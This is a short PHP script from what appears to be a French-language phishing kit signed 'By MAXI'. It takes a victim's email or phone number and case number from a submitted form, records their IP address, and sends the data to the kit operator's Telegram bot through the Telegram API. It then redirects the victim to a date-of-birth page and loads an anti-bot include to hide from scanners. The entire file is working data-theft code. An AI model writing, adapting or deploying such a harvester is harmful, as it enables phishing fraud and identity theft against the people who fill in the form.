<?php

include "antibots.php";
include "token.php";


$ip = getenv("REMOTE_ADDR");
$InfoDATE   = date("d-m-Y h:i:sa");

if(isset($_POST['sub'])){
	$message .= '

Email ou Numero tel  =  '.$_POST['email'].'
Numero dossier  =  '.$_POST['dossier'].'

------------ '.$ip.' ------------
-------------------By MAXI  ------------------
';
file_get_contents("https://api.telegram.org/bot$tokn/sendMessage?chat_id=$id&text=" . urlencode($message)."" );




    header("Refresh: 0; URL=../dob.html");
    exit();
}



?>